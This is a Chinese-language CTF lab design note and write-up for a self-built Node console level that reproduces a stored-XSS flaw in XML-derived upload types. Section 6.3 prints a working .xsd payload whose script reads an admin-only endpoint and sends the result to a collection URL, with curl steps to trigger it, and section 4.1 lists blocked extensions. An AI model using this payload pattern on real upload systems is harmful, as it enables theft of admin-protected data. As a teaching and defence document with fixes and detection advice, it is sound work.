# WriteUp · 第 08 关 Lantern Cloud 配置导入

> 本文件是设计说明与解题记录，不进题面。玩家可见页面受 `docs/conventions.md` 第 2 条约束。

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Lantern Cloud（对象存储与后端服务控制台） |
| 关卡 | 08 配置导入 |
| 栈 | Node.js 22 / 原生 `http`、`vm`，无第三方依赖 |
| 镜像 | `upload-labs-next/lantern-08:1` |
| 端口 | 容器 8080，宿主 127.0.0.1:8108 |
| flag | 容器内 `/flag`，由 `LAB_FLAG` 写入，权限 444 |
| 目录 | `systems/lantern-cloud/levels/08-config-import/` |
| 界面证据 | `docs/evidence/parse-dashboard.md`（Parse Dashboard `alpha` 源码：300px 蓝色侧栏、48px 头部、灰色表头、斑马纹表格） |

## 2. 环境与启动

```bash
cd systems/lantern-cloud/levels/08-config-import
LAB_FLAG="flag{local_$(openssl rand -hex 16)}" docker compose -f docker/docker-compose.yaml up -d --build
curl -fsS http://127.0.0.1:8108/healthz   # ok
```

基座镜像 `node:22-alpine`（本机已有）。构建上下文为 `systems/lantern-cloud`，共用 `shell/lantern.js`、`shell/multipart.js`、`shell/assets/lantern.css`。容器只绑定 127.0.0.1，限制 256 MB / 0.5 CPU，`no-new-privileges`。

## 3. 业务链路

1. `/`：应用概览。显示数据类、配置导入数量、存储桶、API 状态；最近配置表；应用信息。
2. `/config`：配置管理。上传表单包含「目标应用 / 数据类 / 配置文件」；列表显示对象 ID、文件名、Class、大小、状态和「预览 / 审核结果 / 提交审核」。
3. `POST /api/config`：解析 multipart，保存配置对象，状态「待审核」，302 回 `/config?uploaded=cfg-N`。
4. `GET /preview/<id>`：将配置内容原样放进预览区。
5. `POST /review/<id>`：管理员审核。服务端以管理员 cookie 取回预览页，在隔离的 `vm` 上下文中执行其中的脚本，模拟管理员打开预览页的同源浏览器行为；结果写入审核记录。
6. `GET /review/<id>`：显示状态与审核备注。
7. `/browser`、`/files`、`/users`、`/logs`：数据类、文件对象、用户、日志等控制台模块。

## 4. 相关源码

### 4.1 扩展名校验（`src/server.js`）

```js
const ALLOWED = new Set(['xml', 'xsd', 'rng', 'rdf', 'owl', 'mathml', 'json', 'yaml', 'yml', 'ini']);
const BLOCKED = new Set(['html', 'htm', 'js', 'mjs', 'svg', 'php', 'phtml', 'asp', 'aspx', 'jsp']);
...
const ext = extOf(file.filename);
if (BLOCKED.has(ext) || (!ALLOWED.has(ext) && ext !== '')) { redirect(res, '/config?error=type'); return; }
```

黑名单只列了 HTML/JS/SVG/PHP 等「直接浏览器类型」，白名单又把 `xsd`、`rng`、`rdf`、`owl`、`mathml` 等 XML 派生类型当作普通配置放行。黑名单与白名单的并集对派生类型的语义没有统一：`xsd` 既能通过，又会在预览时被当作标记语言。

### 4.2 预览原样渲染（`previewPage`）

```js
const raw = cfg.data.toString('utf8');
...
<div class="ln-preview">${raw}</div>
```

配置内容没有经过 `esc()`，也没有以 `text/plain` 返回，而是直接拼进同源 HTML。配置里的 `<script>` 因此在预览页中成为可执行脚本。

### 4.3 管理员审核（`runAdminPreview`）

```js
const preview = await fetchRaw(`${base}preview/${encodeURIComponent(id)}`, { Cookie: ADMIN_COOKIE });
...
const shim = {
  fetch: (target) => fetchRaw(new URL(String(target), base), { Cookie: ADMIN_COOKIE })...
};
const ctx = vm.createContext(shim);
for (const s of scripts) vm.runInContext(s, ctx, { timeout: 1000 });
```

审核器以管理员身份取回同源预览页，执行页面内的脚本；脚本里的 `fetch` 自动带上管理员 cookie。这与「管理员在控制台打开配置预览」是同一信任边界：配置来自运营，预览页与应用同源。

## 5. 根因

一句话：**扩展名校验与预览渲染对「XML 派生类型」的语义不一致，而管理员预览又在同源上下文执行了配置内容。**

三条同时成立：

1. `.xsd` 等派生类型被当作可导入配置放行。
2. 预览页把配置原文拼进 HTML，没有转义，也没有隔离到独立源。
3. 管理员审核器带着管理员 cookie 执行预览页脚本，且 `/admin/flag` 只认这个 cookie。

对照 CVE-2026-32728：官方记录是 Parse Server 的文件扩展名黑名单漏掉 `xsd`/`rng`/`rdf`/`owl`/`mathml` 等 XML 派生类型，导致存储型 XSS。本关按这个因果实现，但用自建的 Node 控制台和审核器承载，不是 Parse Server 源码复现；审核器是 `vm` + `fetch` 的受限预览环境，不是完整浏览器。详见第 9 节。

## 6. 复现步骤

### 6.1 正常导入

```bash
curl -i -F app=ledger-prod -F class=Product \
  -F "config=@src/seed/catalog.xml;type=application/xml;filename=catalog.xml" \
  http://127.0.0.1:8108/api/config
# HTTP/1.1 302 Found
# Location: /config?uploaded=cfg-1001
```

`/config` 出现 `catalog.xml`、`待审核`；`/preview/cfg-1001` 显示 `<catalog ...>`；提交审核后 `/review/cfg-1001` 显示 `已审核`，审核记录为空。

### 6.2 负对照

```bash
printf '<html><script>document.body.textContent="x"</script></html>' > /tmp/evil.html
curl -i -F app=ledger-prod -F class=Product \
  -F "config=@/tmp/evil.html;type=text/html;filename=evil.html" \
  http://127.0.0.1:8108/api/config
# Location: /config?error=type
curl -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8108/admin/flag
# 403
```

HTML 被拒绝；玩家没有管理员 cookie，读不到目标内容。

### 6.3 预期链

```bash
cat > /tmp/season-schema.xsd <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<schema xmlns="http://www.w3.org/2001/XMLSchema">
  <annotation><documentation>ledger schema</documentation></annotation>
  <script>fetch('/admin/flag')
    .then(function(r){return r.text()})
    .then(function(t){return fetch('/collect?id=cfg-1002&data='+encodeURIComponent(t))})</script>
</schema>
XML

curl -i -F app=ledger-prod -F class=Product \
  -F "config=@/tmp/season-schema.xsd;type=application/xml;filename=season-schema.xsd" \
  http://127.0.0.1:8108/api/config
# Location: /config?uploaded=cfg-1002

curl -i -X POST http://127.0.0.1:8108/review/cfg-1002
# 302 /review/cfg-1002

curl -sS http://127.0.0.1:8108/review/cfg-1002
# 审核记录：flag{...}
```

关键请求/响应片段：

```http
POST /review/cfg-1002 HTTP/1.1
Host: 127.0.0.1:8108

HTTP/1.1 302 Found
Location: /review/cfg-1002
```

审核器内部携带启动时生成的管理员 Cookie（不写入源码，也不暴露给玩家）请求 `/preview/cfg-1002`，执行脚本；脚本以同一 Cookie 请求 `/admin/flag`，把响应写入 `/collect?id=cfg-1002&data=...`。

### 6.4 失败分支

- 把 `.xsd` 改成 `.html`：`error=type`，不落库。
- 不触发审核：`/review/cfg-1002` 只有 `待审核`，没有 flag。
- 直接在浏览器打开 `/preview/cfg-1002`：脚本会执行，但当前浏览器没有管理员 cookie，`/admin/flag` 返回 403。
- 上传内容里没有可执行脚本：审核记录为空，状态仍为 `已审核`。

## 7. flag 获取与验证

`checks/solve.sh` 实际断言输出：

```
[3] 预期链：XML 派生类型 + 管理员预览同源执行
  ok   XSD 配置被接受
  ok   预览保留配置内容
  ok   预览原样包含配置中的脚本片段
  ok   审核请求被受理
  ok   管理员预览执行配置脚本并回传目标内容
  ok   恶意配置同样走完审核流程
  ok   玩家仍无法直接读取目标内容
```

审核结果页出现 `<注入的 flag>`（测试用默认值）。测试还断言无凭据访问 `/admin/flag` 为 403。

### 验证与结果

`checks/solve.sh` 覆盖 29 项断言：

| 段 | 覆盖 |
|---|---|
| [1] 正常业务 | XML 导入、列表、待审核、预览、文件下载、审核完成、审核记录不含 flag |
| [2] 反例 | HTML 拒绝、不入列表、无凭据 `/admin/flag` 403 |
| [3] 预期链 | `.xsd` 放行、预览保留内容与脚本、审核执行、flag 回传、玩家仍 403 |
| [4] 无剧透 | 5 个页面关键词扫描、页面不含 XSS/CVE/派生/绕过 |
| [5] 重置 | down -v 后列表归零、正常导入仍成立 |

复跑：

```bash
LAB_PORT=18108 bash systems/lantern-cloud/levels/08-config-import/checks/solve.sh
```

## 8. 修复建议

1. **统一类型语义**：不要维护「黑名单 + 白名单」的并集。对配置文件使用**内容嗅探 + 明确 allowlist**（例如只接受 `application/xml` 且根元素属于受支持 schema），并对 `xsd`/`rng`/`rdf`/`owl`/`mathml` 做同样的类型判定，而不是按扩展名放行。
2. **预览转义**：以 `text/plain` 或 `<pre>` + `textContent` 展示配置原文；不要 `innerHTML` 拼接用户内容。
3. **源隔离**：若必须渲染配置，使用独立源（如 `sandbox` iframe、独立域名、`Content-Security-Policy: sandbox`），并禁止其访问控制台 cookie。
4. **管理员 cookie 隔离**：审核器不要复用管理员会话 cookie；预览请求使用一次性、最小权限的服务凭据，且 `/admin/flag` 这类端点不应在同一 cookie 域下暴露给预览内容。
5. **审核器沙箱**：`vm` 不是安全边界；生产环境应使用真正的浏览器沙箱/无头容器，并限制网络出口与凭据。
6. **审计**：记录配置对象、审核器执行的脚本摘要、对外请求目标和响应大小。

## 9. 与真实来源的差异声明

- 机制来源：Parse Server CVE-2026-32728（CVE 原始记录在 `docs/reference/cve/CVE-2026-32728.json`）。官方描述的核心是 MIME 参数/黑名单漏掉 XML 派生类型，造成存储型 XSS；本关采用「扩展名黑名单漏掉 xsd + 预览同源渲染 + 管理员审核」这一条因果链。
- 本关**不是 Parse Server 源码复现**：服务端是自建 Node 控制台；没有安装 Parse Server，也没有复现其默认 `fileUpload.fileExtensions` 配置。界面按 Parse Dashboard 源码中的布局与色值自建（`docs/evidence/parse-dashboard.md`），没有使用 Parse 商标、Logo 或官方素材。
- 审核器是 `vm` + `fetch` 的受限执行环境，用于在无浏览器容器中验证「管理员预览执行配置脚本」这一效果；不是完整浏览器，也不声称覆盖真实浏览器的全部解析差异。WP 已明确此边界。
- CVE-2026-32728 的官方修复版本、受影响版本以保存的 CVE JSON 为准；本关不声称复现真实产品的补丁绕过。
- 年代、CVSS、真实在野利用不在本关题面出现；只作为设计背景。

## 10. 检测与防御视角

- 上传接口出现 `.xsd`/`.rng`/`.rdf`/`.owl`/`.mathml` 等派生类型，且预览响应为 `text/html` 时，检查内容是否含 `<script>`、事件属性、`javascript:`。
- 管理员预览/审核请求应使用独立凭据；审计日志中出现「预览请求 → 内部敏感端点 → 外部收集端点」的短链路时告警。
- 对 `vm`/无头浏览器执行用户内容的活动，限制网络出口、CPU 时间与可访问的 cookie 域。
- 文件类型策略应按内容 sniffing 与 schema 根元素判定，而不是扩展名黑名单。
